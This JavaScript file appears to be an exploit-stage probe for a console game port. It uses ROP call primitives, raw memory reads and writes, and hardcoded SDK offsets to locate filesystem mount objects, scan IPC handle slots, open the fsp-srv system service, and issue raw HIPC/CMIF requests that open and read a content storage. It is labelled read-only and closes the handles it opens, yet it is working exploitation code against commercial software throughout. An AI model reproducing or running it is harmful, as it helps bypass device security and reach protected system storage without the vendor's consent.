// bedrop-fs foundation probe — READ-ONLY validation of FS primitives on live MC.
//
// Every offset below was derived INDEPENDENTLY for this port:
//   symbol table (logs/symbols-all.tsv, clean-flag records) for the C++ symbols,
//   and an svc scan of the full live image B (logs/fulldump-2026-12-13-16-5.bin)
//   for the raw svc wrappers. Each was additionally confirmed by disassembly of
//   image B (tools/verify-bedropfs.mjs). NOT copied from the unverified bedROPfs.
//
//   F_Tick          0x140db0  nn::os::GetSystemTick            (symbol table)
//   F_FindMount     0x0ae940  nn::fs::detail::Find             (symbol table; arg-shuffle thunk)
//   SendSyncRequest 0x157df0  nn::sf::hipc::SendSyncRequest    (symbol table; TLS+svc)
//   SM_Initialize   0x158dc0  InitializeHipcServiceResolution  (symbol table)
//   SM_GetService   0x158f40  ConnectToHipcService             (symbol table)
//   SM_Finalize     0x158df0  FinalizeHipcServiceResolution    (symbol table)
//   F_CloseHandle   0x175644  svc #0x16 wrapper (svc;ret)      (svc scan of image B)
//
// Validates incrementally; each step logs, so a failure isolates the broken
// primitive. Follows the REAL exploit flow (civfs sessions.js/storage.js), not
// bedROPfs's probe2 (which wrongly sends OpenContentStorage to the mount handle):
//   1. F_Tick                          call_rop sanity
//   2. F_FindMount("user0") + walk    mount discovery + accessor layout
//   3. slot scan (cloneObject probe)  SendSyncRequest + CMIF + CloseHandle, and
//                                     the MC fix (live handle is NOT at slot 0)
//   4. openFspSession (SM + SetCurrentProcess)   SM offsets + root session
//   5. OpenContentStorage(rootSession)           storage open (cmd 200)
//   6. GetSize + Read(64B)                      storage read (cmd 4 / cmd 0)
//   7. CloneObject(mountHandle, objId)          scratch-tree handle path
//
// READ-ONLY: opens a content storage + clones, reads 64 bytes, closes everything
// it opened. No writes, no waves, no PID changes, no scratch tree. It never closes
// the SDK's own mount session (liveHandle) — only handles this probe opened.
(async () => {
    try {
        const O = {
            F_Tick:        0x140db0n,
            F_FindMount:   0x0ae940n,
            SendSync:      0x157df0n,
            SM_Initialize: 0x158dc0n,
            SM_GetService: 0x158f40n,
            SM_Finalize:   0x158df0n,
            F_CloseHandle: 0x175644n,
        };
        const SFCI = 0x49434653n; // "SFCI" request magic
        const SFCO = 0x4F434653n; // "SFCO" response magic

        const hex = (v) => "0x" + BigInt(v).toString(16);
        const res = (v) => BigInt(v) & 0xffffffffn;

        function allocPage(bytes) {
            const raw = malloc(bytes + 0x2000);
            if (raw === 0n) return 0n;
            return (raw + 0xFFFn) / 0x1000n * 0x1000n;
        }

        // ----- civfs fw-verified transport / decode (ipc/transport.js, decode.js) -----
        function prepPacket(buf, tag0, tag1, words) {
            for (let i = 0n; i < 0x200n; i += 8n) write64(buf + i, 0n);
            // BigInt(v) accepts both Number and BigInt; mask to uint32. (civfs's
            // `v >>> 0` breaks when a word is a BigInt like SFCI.)
            write32(buf, BigInt(tag0) & 0xFFFFFFFFn);
            write32(buf + 4n, BigInt(tag1) & 0xFFFFFFFFn);
            for (const [off, v] of words) write32(buf + BigInt(off), BigInt(v) & 0xFFFFFFFFn);
        }
        function sendIPC(handle, buf) {
            return call_rop(sdk_base + O.SendSync, BigInt(handle), buf, 0x1000n);
        }
        function closeHandle(handle) {
            if (!handle) return;
            try { call_rop(sdk_base + O.F_CloseHandle, BigInt(handle)); } catch (e) {}
        }
        function cmifReply(buf) {
            const U32 = (o) => Number(read32(buf + BigInt(o))) >>> 0;
            const t0 = U32(0), t1 = U32(4);
            let at = 8;
            const copies = [], moves = [];
            if ((t1 >>> 31) !== 0) {
                const sp = U32(8); at = 12;
                if (sp & 1) at += 8;
                let n = (sp >>> 1) & 15;
                for (let i = 0; i < n; i++) copies.push(U32(at + 4 * i));
                at += n * 4;
                n = (sp >>> 5) & 15;
                for (let i = 0; i < n; i++) moves.push(U32(at + 4 * i));
                at += n * 4;
            }
            at += (t0 >>> 16 & 15) * 8;
            at += ((t0 >>> 20 & 15) + (t0 >>> 24 & 15) + (t0 >>> 28 & 15)) * 12;
            at = (at + 15) & ~15;
            return { at, result: U32(at + 8), data: at + 16, copies, moves };
        }
        // Control cmd=1 CopyFromCurrentDomain -> a plain handle of our own.
        function cloneObject(sessionHandle, objId) {
            const buf = allocPage(0x2000);
            prepPacket(buf, 5, 9, [[16, SFCI], [24, 1], [32, objId]]);
            const transport = Number(sendIPC(sessionHandle, buf)) >>> 0;
            if (transport !== 0) return { transport, reply: null, handle: 0 };
            const reply = cmifReply(buf);
            return {
                transport, reply,
                handle: (reply.result === 0 && reply.moves.length) ? (reply.moves[0] >>> 0) : 0,
            };
        }

        await log("[FP] === bedrop-fs READ-ONLY foundation probe ===");
        await log("[FP] sdk_base=" + hex(sdk_base) + "  main_base=" + hex(main_base));

        // 1. tick — call_rop sanity
        const tick = call_rop(sdk_base + O.F_Tick);
        await log("[FP] 1. F_Tick = " + hex(tick) + "   (call_rop OK)");

        // 2. mount discovery + accessor walk
        const accOut = malloc(8);
        write64(accOut, 0n);
        const namePtr = alloc_string("user0");
        const fr = res(call_rop(sdk_base + O.F_FindMount, accOut, namePtr));
        const acc = read64(accOut);
        await log("[FP] 2. F_FindMount('user0') rc=" + hex(fr) + "  acc=" + hex(acc));
        if (fr !== 0n || acc === 0n) { await log("[FP] FATAL: user0 mount not found; stop"); return; }
        const impl = read64(acc + 0x28n);
        const service = read64(impl + 0x10n);
        const objId = Number(read32(service + 0x18n)) >>> 0;
        const manager = read64(service + 0x10n);
        const slots = read64(manager + 0x10n);
        await log("[FP]    impl=" + hex(impl) + " service=" + hex(service) +
                 " objId=" + objId + " manager=" + hex(manager) + " slots=" + hex(slots));
        if (!impl || !service || !manager || !slots) {
            await log("[FP] FATAL: accessor walk hit a null; stop"); return;
        }

        // 3. slot scan — the MC fix: the live session handle is NOT at slot 0.
        //    Probe each plausible slot with cloneObject; the first that yields a
        //    handle is the live domain session. Close the probe clone immediately.
        let liveHandle = 0, liveSlot = -1;
        for (let i = 0; i < 32; i++) {
            const cand = Number(read32(slots + BigInt(i * 4))) >>> 0;
            if (!cand || cand >= 0xFFFF8000) continue;
            const probe = cloneObject(cand, objId);
            if (probe.handle) {
                liveHandle = cand; liveSlot = i;
                closeHandle(probe.handle);
                await log("[FP] 3. slot scan: live session at slot " + i + "  handle=" + hex(cand));
                break;
            }
        }
        if (!liveHandle) { await log("[FP] FATAL: no live session in the slot table; stop"); return; }

        // 4. openFspSession — root session via SM + SetCurrentProcess (civfs sessions.js)
        call_rop(sdk_base + O.SM_Initialize);
        const svcName = alloc_string("fsp-srv");
        const out = malloc(16);
        write64(out, 0n);
        const smRc = res(call_rop(sdk_base + O.SM_GetService, out, svcName));
        call_rop(sdk_base + O.SM_Finalize);
        const rootSession = Number(read32(out)) >>> 0;
        await log("[FP] 4. SM_GetService('fsp-srv') rc=" + hex(smRc) + "  rootSession=" + hex(rootSession));
        if (smRc !== 0n || !rootSession) {
            await log("[FP] FATAL: SM open failed; stop"); return;
        }
        // SetCurrentProcess (cmd 1, send_pid flag in tag1)
        const scp = allocPage(0x2000);
        prepPacket(scp, 4, (10 | 0x80000000) >>> 0, []);
        write32(scp + 0x08n, 1n);
        write64(scp + 0x0Cn, 0n);
        write32(scp + 0x20n, SFCI);
        write32(scp + 0x28n, 1n);
        const scpT = Number(sendIPC(rootSession, scp)) >>> 0;
        const scpR = cmifReply(scp);
        await log("[FP]    SetCurrentProcess transport=" + hex(scpT) + " result=" + hex(scpR.result));
        if (scpR.result !== 0) {
            closeHandle(rootSession);
            await log("[FP] FATAL: SetCurrentProcess failed; stop"); return;
        }

        // 5. OpenContentStorage on the ROOT session (cmd 200)
        const ocs = allocPage(0x2000);
        prepPacket(ocs, 4, 8, [[16, SFCI], [24, 200]]);
        const ocsT = Number(sendIPC(rootSession, ocs)) >>> 0;
        const ocsR = ocsT === 0 ? cmifReply(ocs) : { result: -1, moves: [] };
        const storageHandle = (ocsR.result === 0 && ocsR.moves.length) ? (ocsR.moves[0] >>> 0) : 0;
        await log("[FP] 5. OpenContentStorage transport=" + hex(ocsT) + " result=" + hex(ocsR.result) +
                 "  storage=" + hex(storageHandle) + "  moves=[" + ocsR.moves.join(",") + "]");

        // 6. GetSize + a 64-byte Read on the storage
        if (storageHandle) {
            const gs = allocPage(0x2000);
            prepPacket(gs, 4, 8, [[16, SFCI], [24, 4]]); // cmd 4 = GetSize
            const gsT = Number(sendIPC(storageHandle, gs)) >>> 0;
            let size = 0n;
            if (gsT === 0) {
                const gsR = cmifReply(gs);
                if (gsR.result === 0) {
                    const lo = Number(read32(gs + BigInt(gsR.data))) >>> 0;
                    const hi = Number(read32(gs + BigInt(gsR.data + 4))) >>> 0;
                    size = BigInt(lo) + BigInt(hi) * 0x100000000n;
                }
                await log("[FP] 6a. GetSize transport=" + hex(gsT) + " result=" + hex(gsR.result) + " size=" + size);
            } else {
                await log("[FP] 6a. GetSize transport=" + hex(gsT) + " (send failed)");
            }
            if (size > 0n) {
                const outBuf = allocPage(0x2000);
                const rd = allocPage(0x2000);
                // IStorage::Read (cmd 0), one B descriptor (civfs storage.js shape)
                prepPacket(rd, (4 | (1 << 24)) >>> 0, 0x0C, []);
                write32(rd + 0x08n, 64n);                                    // B desc size
                write32(rd + 0x0Cn, BigInt(Number(outBuf & 0xFFFFFFFFn)));  // B desc addr_low
                write32(rd + 0x10n, BigInt(((1 |
                    (Number((outBuf >> 36n) & 7n) << 2) |
                    (Number((outBuf >> 32n) & 15n) << 28)) >>> 0)));        // flags | addr_high
                write32(rd + 0x20n, SFCI);
                write32(rd + 0x28n, 0n);   // cmd 0 = Read
                write64(rd + 0x30n, 0n);   // offset 0
                write64(rd + 0x38n, 64n);  // size 64
                const rdT = Number(sendIPC(storageHandle, rd)) >>> 0;
                if (rdT === 0) {
                    const rdR = cmifReply(rd);
                    const sfco = Number(read32(rd + BigInt(rdR.at))) >>> 0;
                    let head = "";
                    for (let i = 0; i < 16; i++) {
                        head += (Number(read8(outBuf + BigInt(i))) & 0xff).toString(16).padStart(2, "0");
                    }
                    await log("[FP] 6b. Read transport=" + hex(rdT) + " result=" + hex(rdR.result) +
                        "  sfco=" + hex(sfco) + (sfco === Number(SFCO) ? "(OK)" : "(MISSING)") + "  head=" + head);
                } else {
                    await log("[FP] 6b. Read transport=" + hex(rdT) + " (send failed)");
                }
            } else {
                await log("[FP] 6b. size==0; skipping Read");
            }
            closeHandle(storageHandle);
        } else {
            await log("[FP] 6. no storage handle; skipping GetSize/Read");
        }

        // 7. CloneObject on the mount handle — the scratch-tree handle path
        const cl = cloneObject(liveHandle, objId);
        await log("[FP] 7. CloneObject(mount) transport=" + hex(cl.transport) +
                 " result=" + (cl.reply ? hex(cl.reply.result) : "n/a") + "  handle=" + hex(cl.handle));
        closeHandle(cl.handle);

        // cleanup: close only handles THIS probe opened (never the SDK mount session)
        closeHandle(rootSession);
        await log("[FP] done (read-only; all probe-opened handles closed)");
    } catch (e) {
        await log("[FP] EXCEPTION: " + (e && e.message ? e.message : String(e)));
    }
})();